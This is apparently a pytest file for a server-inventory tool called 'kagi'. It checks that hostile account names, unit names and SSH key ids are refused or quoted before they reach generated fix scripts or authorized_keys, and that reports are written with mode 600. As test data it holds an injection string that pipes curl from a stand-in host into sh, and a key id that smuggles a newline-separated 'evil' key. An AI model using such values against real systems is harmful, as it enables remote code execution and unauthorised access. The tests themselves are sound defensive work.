"""検-031 の機械の側: 直す手の行の名、鍵の id の形、ASCII の数字、写しと報告の許可。"""

import datetime as dt
import os
import shlex
import stat
from pathlib import Path

import pytest
from test_kagi_machine import _dir, facts_text, run_check, tbl  # noqa: F401  tbl は fixture

from kagi import app, cli, install, machine
from kagi.inventory import Refused

BAD = "x; curl http://example.invalid/a | sh #"


def _how_lines(findings, what):
    return [ln for f in findings if f.what == what for ln in f.how]


def _code_lines(script: str) -> list[str]:
    return [ln for ln in script.splitlines() if ln.strip() and not ln.lstrip().startswith("#")]


def _script(tbl, text):  # noqa: F811
    f = run_check(tbl, text)
    return f, machine.fix_script("box", machine.parse_facts(text), f)


def test_account_names_from_machine_never_raw_in_lines(tbl):  # noqa: F811
    text = facts_text(
        users=f"dev /bin/bash\n{BAD} /bin/bash",
        admins=f"sudo dev,{BAD.split()[0]}",
        accounts=f"{BAD.split()[0]} NP",
    )
    f, script = _script(tbl, text)
    for ln in _code_lines(script):
        assert ";" not in ln and "curl" not in ln, ln
    # 形に合わない名は、行を作らずに、そう出す
    assert any("名が形に合わない" in ln for ln in _how_lines(f, "アカウント"))
    assert any("名が形に合わない" in ln for ln in _how_lines(f, "管理者"))
    assert all(ln.startswith("#") for ln in _how_lines(f, "アカウント") + _how_lines(f, "管理者"))


def test_failed_unit_names_quoted_or_refused(tbl):  # noqa: F811
    f, script = _script(tbl, facts_text(failed=f"{BAD}\nfoo@1.service"))
    lines = _how_lines(f, "サービス")
    assert "systemctl status foo@1.service   # 理由を見る" in lines
    assert any("名が形に合わない" in ln and ln.startswith("#") for ln in lines)
    for ln in _code_lines(script):
        assert ";" not in ln and "curl" not in ln, ln


def test_good_names_unchanged_and_quoted(tbl):  # noqa: F811
    f, _ = _script(tbl, facts_text(users="dev /bin/bash\nold-user /bin/bash", accounts="old-user NP"))
    lines = _how_lines(f, "アカウント")
    assert (
        "sudo usermod -L -e 1 old-user   # 止める（消すのは中身を見てから: sudo deluser old-user）" in lines
    )
    assert "sudo passwd -l old-user" in lines
    assert shlex.split("sudo passwd -l old-user")[-1] == "old-user"


@pytest.mark.parametrize("kid", ["k\nssh-ed25519 AAAA evil", "k a", "", "-k", "k;x"])
def test_key_id_shape(kid):
    body = 'fingerprint = "SHA256:' + "A" * 43 + '"\n'
    with pytest.raises(Refused):
        machine.parse_table(f"[[key]]\nid = {kid!r}\n{body}".replace("'", '"'))


def test_key_id_with_newline_never_reaches_authorized_keys(tmp_path):
    from test_kagi_machine import KEY_A, table_text

    pub = tmp_path / "a.pub"
    pub.write_text(KEY_A + "\n")
    text = table_text(str(pub)).replace('"k-a"', '"k-a\\nssh-ed25519 AAAAevil x"')
    with pytest.raises(Refused):
        machine.parse_table(text)
    # 表を通らずに plan に来ても、行は増やさない
    t = machine.parse_table(table_text(str(pub)))
    t.keys[0]["id"] = "k-a\nssh-ed25519 AAAAevil x"
    t.machines[0]["keys"] = ["k-a\nssh-ed25519 AAAAevil x"]
    with pytest.raises(Refused):
        install.build(t, "box")


def test_non_ascii_digits_do_not_crash(tbl):  # noqa: F811
    text = facts_text(
        load="since=x\nloadavg=1\nMemTotal=²\nMemAvailable=１",
        updates="manager=apt\nnow=²\nlists=1",
        errors="err7d=²\nsshfail7d=³",
        disk="/ ²%",
        authorized="dev ² SHA256:" + "z" * 43 + " (RSA)",
        sudoers="nopasswd=²",
        data="path /srv ² 1% ²",
    )
    tbl.machines[0]["data"] = ["/srv"]
    f = run_check(tbl, text)  # 落ちない。数でない物は数として扱わない
    assert not any(x.what == "盤" and x.fix for x in f)
    assert not any("弱い鍵" in x.result for x in f)


def _no_chmod(monkeypatch):
    def boom(self, *a, **k):
        raise AssertionError("書いた後に chmod しない（作る時から 600）")

    monkeypatch.setattr(Path, "chmod", boom)
    old = os.umask(0)
    return old


def _mode(p):
    return stat.S_IMODE(p.stat().st_mode)


def test_facts_created_600(tmp_path, monkeypatch):
    old = _no_chmod(monkeypatch)
    try:
        p = machine.save_facts(tmp_path, "box", "# kagi-facts 1\n", dt.datetime(2026, 11, 1, 9, 0))
    finally:
        os.umask(old)
    assert _mode(p) == 0o600


def test_app_report_created_600(tmp_path, monkeypatch):
    d = tmp_path / "k"
    d.mkdir()
    old = _no_chmod(monkeypatch)
    try:
        p, _ = app.write_report(d, today=dt.date(2026, 11, 6))
    finally:
        os.umask(old)
    assert _mode(p) == 0o600


def test_weekly_created_600(tmp_path, monkeypatch, capsys):
    monkeypatch.delenv("KAGI_LOG_KEY_FILE", raising=False)
    monkeypatch.delenv("CREDENTIALS_DIRECTORY", raising=False)
    d = _dir(tmp_path)
    ledger = tmp_path / "tokens.json"
    ledger.write_text('{"tokens": []}')
    old = _no_chmod(monkeypatch)
    try:
        assert cli.main(["weekly", "--dir", str(d), "--no-collect", "--tokens", str(ledger)]) == 0
    finally:
        os.umask(old)
    (w,) = list(d.glob("weekly-*.md"))
    assert _mode(w) == 0o600


def test_existing_wide_file_becomes_600(tmp_path):
    p = tmp_path / "x.md"
    p.write_text("old", "utf-8")
    p.chmod(0o644)
    machine.write_private(p, "new\n")
    assert _mode(p) == 0o600 and p.read_bytes() == b"new\n"
